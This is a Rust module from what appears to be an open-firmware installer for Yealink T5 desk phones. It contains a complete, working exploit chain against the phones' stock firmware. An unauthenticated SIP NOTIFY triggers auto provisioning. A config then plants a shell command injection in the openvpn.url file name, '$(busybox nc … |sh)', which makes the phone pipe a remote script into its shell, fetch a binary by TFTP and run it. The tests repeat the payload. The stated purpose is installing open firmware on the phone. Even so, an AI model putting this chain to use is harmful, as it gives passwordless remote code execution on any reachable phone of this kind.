//! The installer's half of moving a Yealink T5 on stock 96.86.0.20 and later
//! to Open Desk Phone's boot loader ([`odp_t5x_migrate::protocol`]).
//!
//! That stock refuses a `.rom` that Yealink did not sign, and its U-Boot
//! starts only systems that Yealink signed.  The installer starts the
//! migration through the phone's auto provisioning instead, which needs no
//! password: it sends the phone's `autoServer` an unsolicited SIP NOTIFY
//! whose body is the URL of a config ([`notify`]).  The phone fetches the
//! config, whose `openvpn.url` names a file whose name holds a shell
//! command; `autoServer` puts the name into a shell command twice, so the
//! command runs twice.  The command makes the phone's BusyBox `nc` read
//! the script from the installer and run it.  The script fetches
//! `odp-t5x-migrate` by TFTP, as stock's BusyBox has no `wget`, and starts
//! the program once: a lock file keeps the second run from starting
//! another.  The program follows [`odp_t5x_migrate`]'s steps over HTTP,
//! keeps its backups with the installer, and restarts the phone.

use std::convert::Infallible;
use std::io;
use std::net::{IpAddr, SocketAddr};
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;

use anyhow::{Context, anyhow};
use bytes::Bytes;
use http_body_util::Full;
use hyper::body::Incoming;
use hyper::{Method, Request, Response, StatusCode};
use hyper_util::rt::TokioIo;
use odp_t5x_migrate::protocol::{
    BACKUP, CONFIG, EXITED, LOADER, NO_PROGRAM, ROM, STATUS, Status, TOOL,
};
use rand::distr::{Alphanumeric, SampleString};
use sha2::{Digest, Sha256};
use tftp_rs::handler::{Handler, HandlerError, ReadRequest, WriteRequest};
use tftp_rs::server::ServerConfig;
use tokio::io::AsyncWriteExt;
use tokio::net::{TcpListener, UdpSocket};
use tokio::sync::{mpsc, oneshot, watch};
use tokio::task::JoinHandle;
use tokio::time::Instant;
use tokio_util::sync::CancellationToken;

use crate::family::Progress;
use crate::migrate::{NoUpload, body_text, from_the_phone, reply, store_backup, verdict};
use crate::serve::local_address_for;

/// Where the phone keeps what it fetches.
const TMP: &str = "/tmp";
/// The program's log on the phone.
const LOG: &str = "/tmp/odp-t5x-migrate.log";
/// How long the program may go without a word once it runs.
const SILENCE: Duration = Duration::from_secs(5 * 60);
/// How often the NOTIFY goes out again until the phone has the program.
const AGAIN: Duration = Duration::from_secs(10);
/// How long to wait for the phone's answer to the NOTIFY.
const ANSWER: Duration = Duration::from_secs(2);

/// What a `.rom` carries for the migration, and what the phone fetches.
#[derive(Clone)]
pub struct Files {
    /// `odp-t5x-migrate`, as the `.rom` carries it.
    pub program: Bytes,
    /// `t5x-boot0.img`, as the `.rom` carries it.
    pub loader: Bytes,
    /// The `.rom`, which the program streams into the other bank.
    pub rom: Bytes,
}

/// What the phone did, as the servers saw it.
enum Event {
    /// The phone's auto provisioning fetched the config.
    Config,
    /// The phone's shell connected for the script.
    Script,
    /// The phone asked the TFTP server for this name in the visit's
    /// directory.
    Asked(String),
    /// The program reported; the installer answers whether it goes on.
    Status(Status, oneshot::Sender<bool>),
}

/// One visit's servers, which stop when the session is dropped.
pub struct Session {
    socket: UdpSocket,
    /// The SIP NOTIFY, ready to send.
    notify: Vec<u8>,
    #[cfg(test)]
    script: String,
    events: mpsc::UnboundedReceiver<Event>,
    start_timeout: Duration,
    /// Set once the servers stop, for the connections still open.
    closed: Arc<AtomicBool>,
    _stop_tftp: watch::Sender<bool>,
    tasks: Vec<JoinHandle<()>>,
}

impl Drop for Session {
    fn drop(&mut self) {
        self.stop();
    }
}

/// The name of the file that `openvpn.url` names: the command that reads
/// the script from `server`, which `autoServer` puts into a shell command.
pub fn name(server: SocketAddr) -> String {
    format!("odp$(busybox nc {} {}|sh).tar", server.ip(), server.port())
}

/// The config that the phone's auto provisioning fetches, with `url` as
/// its `openvpn.url`.
pub fn config(url: &str) -> String {
    format!("#!version:1.0.0.1\nopenvpn.url = {url}\n")
}

/// The SIP NOTIFY whose body is `url`: what starts the phone's auto
/// provisioning, which answers to `local`.
pub fn notify(local: SocketAddr, device: IpAddr, port: u16, url: &str) -> Vec<u8> {
    let call = Alphanumeric.sample_string(&mut rand::rng(), 10);
    format!(
        "NOTIFY sip:{device}:{port} SIP/2.0\r\n\
         Via: SIP/2.0/UDP {local};branch=z9hG4bK{call}\r\n\
         From: <sip:odp-installer@{}>;tag={call}\r\n\
         To: <sip:{device}:{port}>\r\n\
         Call-ID: {call}@{}\r\n\
         CSeq: 1 NOTIFY\r\n\
         Max-Forwards: 70\r\n\
         Event: ua-profile\r\n\
         Contact: <sip:odp-installer@{local}>\r\n\
         Content-Type: application/url\r\n\
         Content-Length: {}\r\n\
         \r\n\
         {url}",
        local.ip(),
        local.ip(),
        url.len(),
    )
    .into_bytes()
}

impl Session {
    /// Starts the servers on the address of the interface that reaches
    /// `device`, a phone of `model` that takes the NOTIFY on UDP `port`.
    /// The phone may take `start_timeout` from the first NOTIFY to the
    /// script.  With `force`, the program takes a phone of another model of
    /// the series.  Backups go into `backups`, which must not exist yet;
    /// without it, the servers take no backup.
    pub async fn start(
        device: IpAddr,
        port: u16,
        files: &Files,
        model: &str,
        force: bool,
        backups: Option<PathBuf>,
        start_timeout: Duration,
    ) -> anyhow::Result<Session> {
        let local = local_address_for(device)
            .with_context(|| format!("finding the local address that reaches {device}"))?;
        if let Some(backups) = &backups {
            tokio::fs::create_dir_all(backups.parent().unwrap_or(std::path::Path::new(".")))
                .await
                .with_context(|| format!("creating the parent of {}", backups.display()))?;
            tokio::fs::create_dir(backups)
                .await
                .with_context(|| format!("creating {}", backups.display()))?;
        }
        let dir = Alphanumeric.sample_string(&mut rand::rng(), 16);
        let (events, received) = mpsc::unbounded_channel();

        let udp = std::net::UdpSocket::bind((local, 0)).context("binding the TFTP server")?;
        let tftp = udp.local_addr()?;
        let tcp = TcpListener::bind((local, 0))
            .await
            .context("binding the HTTP server")?;
        let http = tcp.local_addr()?;
        let listener = TcpListener::bind((local, 0))
            .await
            .context("binding the server for the script")?;
        let script_at = listener.local_addr()?;
        let config = config(&format!("http://{http}/{dir}/{}", name(script_at)));
        // The program checks itself against the hash: stock's BusyBox has
        // no `sha256sum` on 96.86.
        let arguments = format!(
            "--model {model} --sha256 {}{}",
            hex::encode(Sha256::digest(&files.program)),
            if force { " --force" } else { "" }
        );
        let script = go(&Go {
            tftp,
            http,
            dir: &dir,
            arguments: &arguments,
        });
        let socket =
            std::net::UdpSocket::bind((local, 0)).context("binding the socket for the NOTIFY")?;
        socket.set_nonblocking(true)?;
        let socket = UdpSocket::from_std(socket)?;
        let notify = notify(
            socket.local_addr()?,
            device,
            port,
            &format!("http://{http}/{dir}/{CONFIG}"),
        );

        let (stop_tftp, stopped) = watch::channel(false);
        let (transfers, mut log) = mpsc::unbounded_channel();
        let handler = Tftp {
            device,
            dir: format!("{dir}/"),
            program: files.program.clone(),
            events: events.clone(),
        };
        let config_tftp = ServerConfig {
            enable_write: false,
            ..ServerConfig::default()
        };
        let serve_tftp = tokio::spawn(async move {
            if let Err(e) =
                tftp_rs::server::run_with_socket(udp, handler, transfers, stopped, config_tftp)
                    .await
            {
                log::warn!("TFTP server: {e:#}");
            }
        });
        let log_tftp = tokio::spawn(async move {
            while let Some(e) = log.recv().await {
                log::debug!("TFTP: {e:?}");
            }
        });

        let closed = Arc::new(AtomicBool::new(false));
        let serve_http = tokio::spawn(serve(
            tcp,
            Arc::new(Served {
                device,
                closed: closed.clone(),
                dir: format!("/{dir}/"),
                config: config.clone(),
                loader: files.loader.clone(),
                rom: files.rom.clone(),
                backups,
                events: events.clone(),
            }),
        ));
        let serve_script = tokio::spawn(serve_script(
            listener,
            Sh {
                device,
                script: script.clone(),
                events,
            },
        ));
        log::info!(
            "{device}: migration servers on the script {script_at}, HTTP {http}, and TFTP {tftp}"
        );
        Ok(Session {
            socket,
            notify,
            #[cfg(test)]
            script,
            events: received,
            start_timeout,
            closed,
            _stop_tftp: stop_tftp,
            tasks: vec![serve_tftp, log_tftp, serve_http, serve_script],
        })
    }

    /// The script the phone's shell runs.
    #[cfg(test)]
    pub fn script(&self) -> &str {
        &self.script
    }

    /// Sends the NOTIFY to the phone's `port`, and returns the first line
    /// of what the phone answers, when it answers.
    async fn send(&self, device: IpAddr, port: u16) -> anyhow::Result<Option<String>> {
        self.socket.send_to(&self.notify, (device, port)).await?;
        let mut packet = [0u8; 1024];
        let Ok(Ok((len, from))) =
            tokio::time::timeout(ANSWER, self.socket.recv_from(&mut packet)).await
        else {
            return Ok(None);
        };
        if from.ip() != device {
            return Ok(None);
        }
        let answer = String::from_utf8_lossy(&packet[..len]).into_owned();
        Ok(answer
            .lines()
            .next()
            .filter(|line| !line.is_empty())
            .map(str::to_owned))
    }

    /// Stops the servers.
    fn stop(&mut self) {
        self.closed.store(true, Ordering::Relaxed);
        for t in &self.tasks {
            t.abort();
        }
    }

    /// Sends the NOTIFY until the phone has the program, and follows the
    /// program; returns once the program is about to restart the phone.
    /// `cancel` stops the program before its next step.
    pub async fn run(
        &mut self,
        device: IpAddr,
        port: u16,
        progress: &Progress,
        cancel: &CancellationToken,
    ) -> anyhow::Result<()> {
        progress.report("Waiting for the phone to run the installer's command", None);
        let started = Instant::now();
        let mut again = Instant::now();
        let mut heard = false;
        let mut since = Instant::now();
        let mut stage = String::new();
        let mut stop = false;
        let mut sent = false;
        let outcome = loop {
            tokio::select! {
                // A retry until the phone has the program.
                () = tokio::time::sleep_until(again), if !sent => {
                    again = Instant::now() + AGAIN;
                    let answer = self.send(device, port).await;
                    log::debug!("{device}: the NOTIFY: {answer:?}");
                }
                () = tokio::time::sleep_until(started + self.start_timeout), if !heard => {
                    break Err(anyhow!(
                        "the phone did not run the installer's command within {} minutes.  Its \
                         auto provisioning has to be on ({}, the default), and UDP port {port} \
                         on the phone has to be open to this computer",
                        self.start_timeout.as_secs() / 60,
                        "auto_provision.pnp_enable"
                    ));
                }
                () = tokio::time::sleep_until(since + SILENCE), if heard => {
                    break Err(anyhow!(
                        "the phone has not reported for {} minutes",
                        SILENCE.as_secs() / 60
                    ));
                }
                () = cancel.cancelled(), if !stop => {
                    stop = true;
                    if !heard {
                        break Err(anyhow!("canceled while the phone starts the migration program"));
                    }
                }
                e = self.events.recv() => match e.expect("the servers hold a sender") {
                    Event::Config => {
                        log::info!("{device}: the phone's auto provisioning fetched the config")
                    }
                    Event::Script if heard => log::debug!("{device}: the command ran again"),
                    Event::Script => {
                        heard = true;
                        since = Instant::now();
                        progress.report("Sending the script", None);
                    }
                    Event::Asked(name) if name == TOOL && !sent => {
                        sent = true;
                        progress.report("Sending the migration program", None)
                    }
                    Event::Asked(name) if name == NO_PROGRAM => {
                        break Err(anyhow!("the phone did not receive the migration program whole"));
                    }
                    Event::Asked(name) => match name.strip_prefix(EXITED) {
                        Some(code) => break Err(anyhow!(
                            "the migration program exited with status {code} before it reported \
                             an outcome; its log is {LOG} on the phone"
                        )),
                        None => log::debug!("{device}: the phone asked for {name}"),
                    },
                    Event::Status(status, answer) => {
                        since = Instant::now();
                        // The program goes on unless the user canceled.
                        let go = !stop;
                        let _ = answer.send(go);
                        match status {
                            Status::Running { done, text, .. } => {
                                if done.is_none() {
                                    stage = text;
                                }
                                progress.report(stage.clone(), done);
                            }
                            Status::Failed { step, why } => break Err(anyhow!(
                                "the migration stopped at its {} step: {why}",
                                step.name()
                            )),
                            // The program restarts the phone once it has
                            // the installer's answer.
                            Status::Ready if go => break Ok(()),
                            Status::Ready => {}
                        }
                    }
                },
            }
        };
        self.stop();
        outcome
    }
}

struct Go<'a> {
    tftp: SocketAddr,
    http: SocketAddr,
    dir: &'a str,
    /// The program's arguments after `--installer`, which start with
    /// `--model`.
    arguments: &'a str,
}

/// The script the phone's shell runs: it fetches the program by
/// TFTP, and starts it in the background once.  `autoServer` runs the
/// command twice, so a lock file keeps the second run from starting another
/// program; the first run makes it under `set -C`, which fails a
/// redirection to a file that is there, and the program removes it when it
/// ends.  A lock of a process that is gone is stale: `/proc` says whether
/// it still runs.
fn go(s: &Go<'_>) -> String {
    let lock = format!("{TMP}/odp-migrate.lock");
    let (host, port) = (s.tftp.ip(), s.tftp.port());
    format!(
        "#!/bin/sh\n\
         # Written by the Open Desk Phone installer.\n\
         go() {{\n\
         \t( set -C; echo $$ > {lock} ) 2>&- || {{\n\
         \t\t[ -d \"/proc/$(cat {lock} 2>/dev/null)\" ] && return 0\n\
         \t\trm -f {lock}\n\
         \t\techo $$ > {lock} || return 0\n\
         \t}}\n\
         \tcd {TMP} || return 1\n\
         \trm -f {TOOL}\n\
         \ttftp -g -r {dir}/{TOOL} -l {TOOL} {host} {port} || {{\n\
         \t\ttftp -g -r {dir}/{NO_PROGRAM} -l {TOOL} {host} {port}\n\
         \t\treturn 1\n\
         \t}}\n\
         \tchmod 755 {TOOL}\n\
         \t./{TOOL} --installer http://{http}/{dir}/ {arguments} >{LOG} 2>&1 </dev/null &\n\
         \techo $! > {lock}\n\
         }}\n\
         go\n",
        dir = s.dir,
        http = s.http,
        arguments = s.arguments,
    )
}

/// Serves the program and tells the session every name in the visit's
/// directory the phone asks for.
struct Tftp {
    device: IpAddr,
    /// The visit's directory, ending in `/`.
    dir: String,
    program: Bytes,
    events: mpsc::UnboundedSender<Event>,
}

impl Handler for Tftp {
    type Reader = io::Cursor<Bytes>;
    type Writer = NoUpload;

    async fn read(
        &self,
        request: ReadRequest<'_>,
    ) -> Result<(Self::Reader, Option<u64>), HandlerError> {
        from_the_phone(request.peer, self.device)?;
        let Some(name) = request.filename.strip_prefix(&self.dir) else {
            return Err(HandlerError::not_found(anyhow!("not offered")));
        };
        let _ = self.events.send(Event::Asked(name.into()));
        if name != TOOL {
            return Err(HandlerError::not_found(anyhow!("not offered")));
        }
        let len = self.program.len();
        Ok((io::Cursor::new(self.program.clone()), Some(len as u64)))
    }

    async fn write(&self, _: WriteRequest<'_>) -> Result<Self::Writer, HandlerError> {
        Err(HandlerError::access_violation(anyhow!("no uploads")))
    }
}

/// Answers each of the phone's connections with the script, and tells the
/// session.
async fn serve_script(listener: TcpListener, sh: Sh) {
    loop {
        let Ok((mut stream, peer)) = listener.accept().await else {
            continue;
        };
        if peer.ip() != sh.device {
            continue;
        }
        let _ = sh.events.send(Event::Script);
        let script = sh.script.clone();
        tokio::spawn(async move {
            // The shell reads the script to its end, then runs it.
            if let Err(e) = stream.write_all(script.as_bytes()).await {
                log::debug!("sending the script to {peer}: {e}");
            }
            let _ = stream.shutdown().await;
        });
    }
}

async fn serve(tcp: TcpListener, files: Arc<Served>) {
    loop {
        let Ok((stream, peer)) = tcp.accept().await else {
            continue;
        };
        let files = files.clone();
        tokio::spawn(async move {
            let service = hyper::service::service_fn(move |req| {
                let files = files.clone();
                async move { Ok::<_, Infallible>(respond(&files, peer, req).await) }
            });
            if let Err(e) = hyper::server::conn::http1::Builder::new()
                .serve_connection(TokioIo::new(stream), service)
                .await
            {
                log::debug!("migration server connection from {peer}: {e}");
            }
        });
    }
}

/// The server for the script.
struct Sh {
    device: IpAddr,
    script: String,
    events: mpsc::UnboundedSender<Event>,
}

struct Served {
    device: IpAddr,
    /// Set once the servers stop.
    closed: Arc<AtomicBool>,
    /// The visit's directory, with a `/` at either end.
    dir: String,
    /// The config for the phone's auto provisioning.
    config: String,
    loader: Bytes,
    rom: Bytes,
    backups: Option<PathBuf>,
    events: mpsc::UnboundedSender<Event>,
}

async fn respond(
    files: &Served,
    peer: SocketAddr,
    req: Request<Incoming>,
) -> Response<Full<Bytes>> {
    if let Err(e) = from_the_phone(peer, files.device) {
        log::debug!("{peer}: {e}");
        return reply(StatusCode::FORBIDDEN, "");
    }
    if files.closed.load(Ordering::Relaxed) {
        return reply(StatusCode::SERVICE_UNAVAILABLE, "");
    }
    let path = req.uri().path().to_owned();
    let Some(name) = path.strip_prefix(&files.dir) else {
        return reply(StatusCode::NOT_FOUND, "");
    };
    match (req.method(), name) {
        (&Method::GET, CONFIG) => {
            let _ = files.events.send(Event::Config);
            reply(StatusCode::OK, files.config.clone())
        }
        (&Method::GET, LOADER) => reply(StatusCode::OK, files.loader.clone()),
        // The length of the answer is what tells the program how far the
        // file has to go.
        (&Method::GET, ROM) => reply(StatusCode::OK, files.rom.clone()),
        (&Method::POST, STATUS) => {
            let status = match body_text(req.into_body()).await.and_then(|text| {
                text.parse::<Status>()
                    .map_err(|e| reply(StatusCode::BAD_REQUEST, e))
            }) {
                Ok(status) => status,
                Err(answer) => return answer,
            };
            log::info!("{peer}: {status}");
            let (answer, answered) = oneshot::channel();
            let _ = files.events.send(Event::Status(status, answer));
            verdict(answered.await)
        }
        (&Method::PUT, name) if name.starts_with(BACKUP) => {
            store_backup(files.backups.as_deref(), &name[BACKUP.len()..], req).await
        }
        // The file that `openvpn.url` names, whose name is the command: it
        // holds nothing.
        (&Method::GET, name) => {
            log::info!("{peer}: the phone asked for {name:?}, and got nothing");
            reply(StatusCode::OK, "")
        }
        _ => reply(StatusCode::NOT_FOUND, ""),
    }
}

/// What the script has the phone do, for a stand-in for the phone.
#[cfg(test)]
#[derive(Debug, PartialEq, Eq)]
pub struct Commands {
    /// Where the phone fetches the program by TFTP, and the file's name
    /// there, in the visit's directory.
    pub program: (SocketAddr, String),
    /// The program's command line, after `odp-t5x-migrate`.
    pub arguments: Vec<String>,
}

/// Reads from the script ([`Session::script`]) what the phone's shell runs.
#[cfg(test)]
pub fn commands(script: &str) -> Option<Commands> {
    let line = |flag: &str| script.lines().find(|l| l.contains(&format!("{flag} ")));
    // `tftp -g -r DIR/odp-t5x-migrate -l odp-t5x-migrate HOST PORT || {`
    let [tftp, "-g", "-r", remote, "-l", local, host, port, ..] =
        line("tftp -g")?.split_whitespace().collect::<Vec<_>>()[..]
    else {
        return None;
    };
    let _ = (tftp, local);
    let port: u16 = port.trim_end_matches('{').parse().ok()?;
    // `./odp-t5x-migrate --installer URL/ ARGUMENTS >LOG 2>&1`
    let arguments = line("--installer")?
        .split_once("./odp-t5x-migrate ")?
        .1
        .split(" >")
        .next()?
        .trim();
    Some(Commands {
        program: (format!("{host}:{port}").parse().ok()?, remote.to_owned()),
        arguments: arguments.split_whitespace().map(str::to_owned).collect(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The script uses only what the BusyBox of stock 96.86.0.20 has, the
    /// oldest the installer meets: it has no `wget`, and no `rmdir`.
    #[test]
    fn the_script_needs_no_applet_that_stock_busybox_lacks() {
        let script = go(&Go {
            tftp: "127.0.0.1:4690".parse().unwrap(),
            http: "127.0.0.1:8080".parse().unwrap(),
            dir: "d0123456789abcdef",
            arguments: "--model T54W --sha256 00",
        });
        // The applets of BusyBox 1.10.3, as stock 96.86.0.20 has it, and
        // the shell's own commands.
        const HAS: &[&str] = &[
            "ash", "cat", "chmod", "cp", "echo", "grep", "kill", "mkdir", "rm", "sed", "sh",
            "sleep", "sync", "tar", "test", "tftp", "[",
        ];
        const BUILTIN: &[&str] = &["go", "go()", "set", "cd", "return", "true", "false"];
        for line in script.lines().filter(|l| !l.starts_with('#')) {
            for command in line.split([';', '|', '{', '}']) {
                // The lock's subshell is `( … ) 2>&-`; a redirection is
                // not a command.
                let Some(word) = command
                    .split_whitespace()
                    .filter(|w| *w != "(" && *w != ")")
                    .find(|w| !w.starts_with(['>', '<']) && !w.starts_with("2>"))
                else {
                    continue;
                };
                let run = word.trim_start_matches(['$', '(', '"']);
                let known = BUILTIN.contains(&run)
                    || HAS.contains(&run.trim_start_matches("./"))
                    || run == "./odp-t5x-migrate";
                assert!(known, "{word:?} in {line:?}");
            }
        }
        let commands = commands(&script).unwrap();
        assert_eq!(
            commands.program,
            (
                "127.0.0.1:4690".parse().unwrap(),
                "d0123456789abcdef/odp-t5x-migrate".into()
            )
        );
        assert_eq!(
            commands.arguments,
            [
                "--installer",
                "http://127.0.0.1:8080/d0123456789abcdef/",
                "--model",
                "T54W",
                "--sha256",
                "00"
            ]
        );
        assert!(script.ends_with("go\n"));
    }

    #[tokio::test]
    async fn serves_the_program_by_tftp() {
        let local: IpAddr = "127.0.0.1".parse().unwrap();
        let session = Session::start(
            local,
            5059,
            &Files {
                program: Bytes::from_static(b"program"),
                loader: Bytes::from_static(b"loader"),
                rom: Bytes::from_static(b"rom"),
            },
            "T54W",
            false,
            None,
            Duration::from_secs(60),
        )
        .await
        .unwrap();
        let commands = commands(session.script()).unwrap();
        assert_eq!(
            commands.arguments[4..].to_vec(),
            ["--sha256", &hex::encode(Sha256::digest(b"program"))]
        );
        assert_eq!(
            crate::mock_phone::tftp(commands.program.0, &commands.program.1)
                .await
                .unwrap(),
            b"program"
        );
        // Another name in the visit's directory is not offered.
        assert!(
            crate::mock_phone::tftp(commands.program.0, &format!("{}x", commands.program.1))
                .await
                .is_err()
        );
        // Again, as another program.
        let again = tokio::spawn({
            let (server, name) = commands.program;
            async move { crate::mock_phone::tftp(server, &name).await }
        });
        let _ = tokio::time::timeout(Duration::from_secs(5), again)
            .await
            .unwrap()
            .unwrap();
    }

    #[test]
    fn the_notify_names_the_config() {
        let url = "http://192.0.2.1:8080/0123456789abcdef/odp-installer.cfg";
        let packet = notify(
            "192.0.2.1:40000".parse().unwrap(),
            "192.0.2.5".parse().unwrap(),
            5059,
            url,
        );
        let text = String::from_utf8(packet).unwrap();
        assert!(text.starts_with("NOTIFY sip:192.0.2.5:5059 SIP/2.0\r\n"));
        for header in [
            "Via: SIP/2.0/UDP 192.0.2.1:40000;branch=z9hG4bK",
            "CSeq: 1 NOTIFY\r\n",
            "Max-Forwards: 70\r\n",
            "Event: ua-profile\r\n",
            "Content-Type: application/url\r\n",
            &format!("Content-Length: {}\r\n", url.len()),
        ] {
            assert!(text.contains(header), "{header:?} in {text}");
        }
        assert!(text.ends_with(&format!("\r\n\r\n{url}")));
        assert_eq!(
            config("http://192.0.2.1:8080/d/odp$(busybox nc 192.0.2.1 40001|sh).tar"),
            "#!version:1.0.0.1\nopenvpn.url = http://192.0.2.1:8080/d/odp$(busybox nc \
             192.0.2.1 40001|sh).tar\n"
        );
    }
}
